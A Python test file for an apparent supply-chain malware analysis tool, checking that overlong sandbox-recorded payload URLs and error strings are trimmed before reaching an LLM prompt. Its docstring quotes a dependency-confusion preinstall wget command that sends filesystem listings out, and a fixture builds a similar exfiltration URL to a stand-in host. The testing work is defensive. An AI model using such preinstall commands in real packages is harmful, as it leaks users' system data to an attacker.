"""The bundle around the signals is bounded too.

A dependency-confusion PoC can run `wget "...&ls1=$(ls /*)&ls2=$(ls /*/*)..."` from preinstall.
The sandbox records the request whole in `execution.remote_payload_attempts` (tens of KB of
filesystem listing in the URL), which `model_input` must trim. Otherwise, even at the smallest
input the prompt does not fit the model's context and the analysis is dead-lettered.
"""

from __future__ import annotations

import json
from typing import Any

from hyena_contracts import ExecutionReport, RemotePayloadAttempt, StageOutcome
from hyena_llm.semantic import MODEL_INPUT_VARIANT
from hyena_llm.semantic import model_input as _model_input

from tests.llm.test_local import make_input

LISTING = "&ls1=" + "+".join(f"/bin/tool-{index:05d}" for index in range(2_000))
URL = "http://exfil.example.invalid/?user=node&host=10.0.0.3" + LISTING


def _with_a_long_payload_url(attempts: int = 3, error: str | None = None):
    value, _ = make_input()
    value.dast_signals.execution = ExecutionReport(
        remote_payload_attempts=[
            RemotePayloadAttempt(url=URL, method="GET", sinkholed=True) for _ in range(attempts)
        ],
    )
    if error is not None:
        value.dast_signals.outcome = StageOutcome.PARTIAL
        value.dast_signals.error = error
    return value


def model_input(value, **kwargs: Any) -> Any:
    return _model_input(value, **kwargs)


def _size(result: dict) -> int:
    return len(json.dumps(result, ensure_ascii=False, separators=(",", ":")))


def test_a_long_request_url_does_not_hold_the_input_over_its_ceiling() -> None:
    assert len(URL) > 30_000
    value = _with_a_long_payload_url()

    result = model_input(value, max_chars=9_000)

    assert _size(result) <= 9_000 + 1_000  # the policy block is written after the trim
    attempts = result["dast_signals"]["execution"]["remote_payload_attempts"]
    assert all(len(attempt["url"]) <= 401 for attempt in attempts)
    assert result["input_policy"]["truncated_bundle_items"] > 0
    assert result["input_policy"]["variant"] == MODEL_INPUT_VARIANT


def test_a_long_bundle_error_is_cut() -> None:
    value = _with_a_long_payload_url(attempts=0, error="npm stderr: " + "x" * 20_000)

    result = model_input(value)

    assert len(result["dast_signals"]["error"]) <= 601
    assert result["dast_signals"]["error"].startswith("npm stderr: ")


def test_the_execution_report_gives_way_before_the_input_overflows() -> None:
    """Many attempts, each already cut: still too much for the smallest ceiling."""

    value = _with_a_long_payload_url(attempts=200)

    result = model_input(value, max_chars=9_000)

    assert _size(result) <= 9_000 + 1_000
    execution = result["dast_signals"]["execution"]
    assert execution is None or len(execution["remote_payload_attempts"]) < 20


def test_an_ordinary_execution_report_reaches_the_model_unchanged() -> None:
    value, _ = make_input()
    value.dast_signals.execution = ExecutionReport(
        remote_payload_attempts=[
            RemotePayloadAttempt(url="https://registry.npmjs.org/left-pad", method="GET")
        ],
    )

    result = model_input(value)

    assert result["dast_signals"]["execution"]["remote_payload_attempts"][0]["url"] == (
        "https://registry.npmjs.org/left-pad"
    )
    assert result["input_policy"]["truncated_bundle_items"] == 0
